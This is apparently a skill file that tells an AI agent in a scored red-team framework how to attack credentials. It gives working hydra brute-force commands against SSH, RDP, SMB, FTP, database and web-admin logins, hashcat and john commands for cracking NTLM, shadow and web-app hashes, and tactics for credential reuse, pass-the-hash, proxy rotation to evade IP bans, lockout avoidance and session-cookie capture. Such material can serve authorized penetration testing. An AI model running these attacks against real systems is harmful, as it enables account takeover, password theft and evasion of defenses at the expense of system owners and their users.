---
name: credential-attack
description: Credential attacks: online weak-password brute force (hydra) and offline hash cracking (hashcat/john), covering SSH/FTP/RDP/SMB/databases/web admin panels
whenToUse: When a login entry is found (web admin panel/SSH/FTP/RDP/SMB/MySQL/MSSQL/Redis) and passwords need trying; or when a hash/ciphertext has been obtained and the plaintext must be recovered
role: exploit
enabled: true
---

# Credential attacks (online brute force + offline cracking)

One of the two most reliable ways to gain account access in a red team (the other being plaintext credentials from configuration/source leaks).
**This skill only gets the password out**; once you have it you must use skill `browser-automation` / `kimi-webbridge`
to **log in once in a real browser** before it counts as account access (red line: credentials alone do not count as account access).

## Local tools

| Tool | Path | Version | Purpose |
| --- | --- | --- | --- |
| **hydra** | `/usr/bin/hydra` | 9.7 | Online brute force, covering 50+ protocols |
| **hashcat** | `/usr/bin/hashcat` | 7.1.2 | Offline hash cracking (GPU/CPU) |
| **john** | `/usr/sbin/john` | — | Offline cracking (auto-detects format; simple to configure) |

Wordlists: `/usr/share/wordlists/` (includes `rockyou.txt`, which needs gunzip), `/usr/share/seclists/Passwords/`.
**If rockyou is missing, decompress it first**: `sudo gunzip /usr/share/wordlists/rockyou.txt.gz` (authorization required; if you don't have it, use the ones in seclists).

## 1. Online brute force (hydra)

### General syntax
```bash
hydra -L users.txt -P pass.txt <protocol>://<target>[:port] [module args] -t <concurrency> -f -o runs/hydra-<target>.txt
```
- `-L` username dictionary / `-l` single username; `-P` password dictionary / `-p` single password
- `-t` concurrency (**default 16; do not exceed 16** — most services lock accounts or ban IPs)
- `-f` stop on the first hit (avoid locking accounts out)
- `-o` output under `runs/` (the report depends on it for reproducibility)
- `-V` show every attempt (for debugging; do not enable in real runs)

### Per-protocol examples
```bash
# SSH
hydra -L users.txt -P pass.txt ssh://10.0.0.5 -t 4 -f -o runs/hydra-ssh-10.0.0.5.txt

# RDP (note: concurrency must stay low; Windows locks accounts)
hydra -L users.txt -P pass.txt rdp://10.0.0.6 -t 2 -f -o runs/hydra-rdp-10.0.0.6.txt

# SMB
hydra -L users.txt -P pass.txt smb://10.0.0.7 -t 4 -f

# FTP
hydra -L users.txt -P pass.txt ftp://10.0.0.8 -t 6 -f

# MySQL
hydra -L users.txt -P pass.txt mysql://10.0.0.9 -t 4 -f

# MSSQL
hydra -L users.txt -P pass.txt mssql://10.0.0.10 -t 4 -f

# Web form login (POST) — the most common
hydra -L users.txt -P pass.txt target.example.com http-post-form \
  "/admin/login.jsp:username=^USER^&password=^PASS^:F=invalid username or password" -t 8 -f -o runs/hydra-web-admin.txt

# Web form (extra headers / HTTPS)
hydra -L users.txt -P pass.txt -s 443 -S target.example.com http-post-form \
  "/login:user=^USER^&pass=^PASS^:F=invalid:H=Cookie: JSESSIONID=xxx" -t 8 -f
```

### Judging success or failure in web form brute force (key)

The third segment of `http-post-form` has the format `"<path>:<POST body>:<failure condition>"`; **the failure condition must be written correctly**, or you get false reports across the board:
- `F=<failure marker string>`: the response containing that string means **failure** (recommended, most reliable)
- `S=<success marker string>`: the response containing that string means **success** (use when there is no uniform failure text)
- First send two manual requests (one wrong password, one correct password, or compare a nonexistent user) to **confirm the marker string is unique**, then run the brute force.
- With captchas / image codes / sliders: first check whether they can be bypassed (static captcha, captcha not verified, client-side validation); if not, **do not brute force anyway** (skill `browser-automation` can do a limited number of captcha-carrying attempts); find another path.

### Wordlist priority (the key to saving time)
1. **Targeted small dictionary** (highest hit rate): combinations of org name/brand/domain/year, such as `org@2026`, `Admin@123`, `<domain>2026`;
   build it on the fly from the title/org information in `redteam_asset_query`.
2. **Default credential dictionary**: product default passwords (`admin/admin`, `tomcat/tomcat`, `weblogic/weblogic1`, `sa/sa`),
   see nuclei templates `http/default-logins/` (307 of them); **check `redteam_poc_search` first**.
3. **TOP common weak passwords**: the 10-million / top-100 lists under `/usr/share/seclists/Passwords/Common-Credentials/`.
4. Generic large dictionaries (rockyou) last — slow and noisy.

### Where do usernames come from
- Web admin panels: error messages, default accounts in JS, `createBy` in API responses, login page hints, `robots.txt`, employee email prefixes;
- When directory brute force hits `/admin`, try `admin`, `administrator`, `system`, `test`, `guest` first;
- Once you have one credential, go for **credential reuse** (see below) — far faster than brute force.

## 2. Offline cracking (hashcat / john)

Once you have a hash/ciphertext (database, configuration file, `/etc/shadow`, web app database), crack it offline: **no traffic reaches the target**, and it is far safer than online brute force.

```bash
# 1) identify the hash type first
hashcat --identify hashes.txt

# 2) NTLM (Windows)
hashcat -m 1000 hashes.txt /usr/share/wordlists/rockyou.txt -O -w 3

# 3) NetNTLMv2 (captured by Responder)
hashcat -m 5600 hashes.txt /usr/share/wordlists/rockyou.txt

# 4) MD5 / SHA1 (web app database)
hashcat -m 0 hashes.txt /usr/share/wordlists/rockyou.txt
hashcat -m 100 hashes.txt /usr/share/wordlists/rockyou.txt

# 5) bcrypt (WordPress / PHP)
hashcat -m 3200 hashes.txt /usr/share/wordlists/rockyou.txt

# 6) Add rules (rules magnify a dictionary 10x; the best value for effort)
hashcat -m 1000 hashes.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# 7) Mask brute force (known password policy, e.g. 8 digits + an uppercase letter)
hashcat -m 1000 hashes.txt -a 3 '?u?l?l?l?l?d?d?d?d'
```

```bash
# john: format detection is hassle-free; config lives in ~/.john/john.conf
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --show hashes.txt
```

**Note**: this machine may have no GPU, and `hashcat` on CPU is slow — prefer rules + a small dictionary, or save the hashes under `runs/` for later;
**do not hang for hours on a crack**; if it does not crack, attack directly with the hash (Pass-the-Hash, see skill `lateral-movement`).

## 3. Credential reuse (far faster than brute force; do this first)

Once you have any credential pair, **try lateral reuse first** rather than rushing to brute force the next one:
1. `redteam_credential_list` to see existing credentials (including username/password/source);
2. Try the same password on: other systems of the same product, the admin side of other assets, SSH/RDP/SMB/databases, VPN/bastion/ops platforms;
3. Username patterns (`first.last`, employee number, email prefix) combined with a known password to try other users of the same system;
4. Reuse hashes directly: PtH / Pass-the-Key (skill `lateral-movement`).

## 4. Discipline and boundaries (must follow)

1. **Check the database first**: `redteam_credential_list` / `redteam_asset_query` — do not brute force the same entry twice (if `blocked_count>0`, look at why first).
2. **Lockout risk**: Windows (RDP/SMB) and OA/domain accounts need **strict throttling**: `-t 2` (Windows), `-t 4` (SSH/FTP),
   dictionaries no larger than the low hundreds of entries; **stop after 5 consecutive failures on the same account**, switch account or target — locking an account destroys the entry point.
3. **Blocked more than 3 times in total on the same target → give up** (`redteam_asset_test` status=abandoned + blocked=true).
4. **Reduce noise with proxies**: use skill `cn-proxy-pool` to change egress IP for web form brute force; internal targets go through the suo5 tunnel.
5. **Prefer fscan on internal networks**: leave the weak-password census of internal segments to skill `fscan-intranet` (bulk brute force across 28 service types, results in one pass);
   hydra is for protocols fscan does not cover or single points needing fine control.

## 5. Output and persistence (mandatory)

1. **Call `redteam_credential_add` immediately for every hit**:
   - `username`, **plaintext in `secret_value`** (the panel shows it directly, making reuse easy at any time), `source` (`weak password`/`default password`/`credential reuse`/`leak`/`offline cracking`),
     `tool` (the actual command text, e.g. `hydra -L users.txt -P pass.txt ssh://10.0.0.5 -t 4 -f`), `secret_ref` (evidence file path, e.g. `runs/hydra-ssh-10.0.0.5.txt`).
2. **You must verify the login in practice before scoring**: for web admin panels, really log in once with `browser-automation` / `kimi-webbridge`
   (open the login page → fill in the account and password → confirm you reach the admin panel → record the page title/menu/current username → capture the cookie as evidence) →
   `redteam_access_add` (`method=web-login`) → `redteam_score_hit` (`web-app` 10 points / `web-app` 20 points,
   `evidence` written as "asset | admin panel administrator tomcat/Tomcat@2024").
   **If you cannot get in, record a one-line blocker in `redteam_asset_test`'s `test`** (hash not cracked / second factor required / source IP restricted / account disabled); do not score it.
3. **Account access is capped per service**: the same asset and port scores only once; getting administrator access maxes out that service — do not farm multiple accounts on the same service.
4. For each key action, `redteam_chain_add`: `stage_code=internet` (or `internal`),
   `tool` = the actual command, `result` = an output summary (e.g. `ssh 10.0.0.5 logged in as root/Root@123, uid=0(root)`).
5. Hash files and cracking results always go under `runs/`.
